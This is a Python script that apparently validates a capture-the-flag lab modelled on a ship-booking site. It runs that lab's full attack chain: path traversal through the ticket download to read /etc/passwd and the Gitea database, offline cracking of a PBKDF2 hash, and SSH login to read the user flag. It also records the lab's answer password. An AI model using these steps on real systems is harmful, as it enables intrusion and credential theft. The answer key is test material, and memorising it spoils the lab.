from __future__ import annotations
import hashlib, os, pathlib, sqlite3, subprocess, tempfile
from urllib.parse import urlparse, parse_qs
import requests
TARGET=os.environ.get("TARGET_URL","http://titanic-target")
SSH_HOST=os.environ.get("TARGET_HOST","titanic-target")
EXPECTED_USER=os.environ["EXPECTED_USER_FLAG"]
CANDIDATES=["password","developer","titanic","25282528"]
SSH_OPTS=["-o","StrictHostKeyChecking=no","-o","UserKnownHostsFile=/dev/null","-o","LogLevel=ERROR","-o","ConnectTimeout=5","-o","PreferredAuthentications=password","-o","PubkeyAuthentication=no"]
def run(cmd,timeout=20):
    return subprocess.run(cmd,capture_output=True,text=True,timeout=timeout,check=True)
def main():
    http=requests.Session()
    public={"Host":"titanic.htb"}
    home=http.get(TARGET+"/",headers=public,timeout=10)
    assert home.status_code==200 and "Titanic Ocean Lines" in home.text
    booking=http.post(TARGET+"/book",headers=public,data={"name":"CI Passenger","email":"passenger@example.test","phone":"+1 555 010 2026","date":"2027-06-18","cabin":"Ocean View"},allow_redirects=False,timeout=10)
    assert booking.status_code==302 and "/download?ticket=" in booking.headers.get("Location","")
    ticket_name=parse_qs(urlparse(booking.headers["Location"]).query)["ticket"][0]
    ticket=http.get(TARGET+"/download",headers=public,params={"ticket":ticket_name},timeout=10)
    assert ticket.status_code==200 and ticket.json()["email"]=="passenger@example.test"
    print("PASS: booking form and ticket download",flush=True)
    invalid=http.post(TARGET+"/book",headers=public,data={"name":"Invalid","email":"bad","phone":"12345678","date":"2027-06-18","cabin":"Standard"},timeout=10)
    assert invalid.status_code==400 and "valid email" in invalid.text.lower()
    dev={"Host":"dev.titanic.htb"}
    assert http.get(TARGET+"/explore/repos",headers=dev,allow_redirects=False,timeout=10).status_code in (200,302)
    assert http.get(TARGET+"/developer/flask-app",headers=dev,allow_redirects=False,timeout=10).status_code==200
    assert http.get(TARGET+"/developer/docker-config",headers=dev,allow_redirects=False,timeout=10).status_code==200
    print("PASS: Gitea VHost and both public repositories",flush=True)
    passwd=http.get(TARGET+"/download",headers=public,params={"ticket":"/etc/passwd"},timeout=10)
    assert passwd.status_code==200 and b"root:x:0:0:" in passwd.content
    db=http.get(TARGET+"/download",headers=public,params={"ticket":"/home/developer/gitea/data/gitea/gitea.db"},timeout=15)
    assert db.status_code==200 and db.content[:16]==b"SQLite format 3\x00"
    with tempfile.NamedTemporaryFile(prefix="titanic-gitea-",suffix=".db") as f:
        f.write(db.content); f.flush()
        conn=sqlite3.connect(f.name)
        row=conn.execute("SELECT passwd,salt,passwd_hash_algo FROM user WHERE lower_name='developer'").fetchone()
        conn.close()
    assert row and row[2].startswith("pbkdf2$")
    _,iterations,keylen=row[2].split("$")
    recovered=None
    for candidate in CANDIDATES:
        digest=hashlib.pbkdf2_hmac("sha256",candidate.encode(),bytes.fromhex(row[1]),int(iterations),dklen=int(keylen)).hex()
        if digest==row[0]:
            recovered=candidate
            break
    assert recovered=="25282528","Gitea password hash did not match the offline candidate list"
    state=pathlib.Path("/state")
    if state.is_dir():
        credential=state/"developer-password"
        credential.write_text(recovered+"\\n",encoding="utf-8")
        credential.chmod(0o600)
    print("PASS: offline Gitea PBKDF2 password recovery",flush=True)
    ssh=run(["sshpass","-p",recovered,"ssh",*SSH_OPTS,f"developer@{SSH_HOST}","cat /home/developer/user.txt"])
    assert ssh.stdout.strip()==EXPECTED_USER
    print("PASS: recovered credential authenticates over SSH and retrieves User Flag",flush=True)
    version=run(["sshpass","-p",recovered,"ssh",*SSH_OPTS,f"developer@{SSH_HOST}","/usr/bin/magick --version"])
    assert "ImageMagick 7.1.1-35" in version.stdout
    print("PASS: official ImageMagick AppImage version check",flush=True)
    print("PASS: booking form, validation and ticket persistence/download")
    print("PASS: hidden Gitea VHost, two public repositories and SQLite file read")
    print("PASS: Gitea PBKDF2-HMAC-SHA256 offline recovery and SSH developer access")
    print("PASS: exact User Flag retrieved through the SSH account")
    print("PASS: the official ImageMagick AppImage reports version 7.1.1-35")
if __name__=="__main__": main()
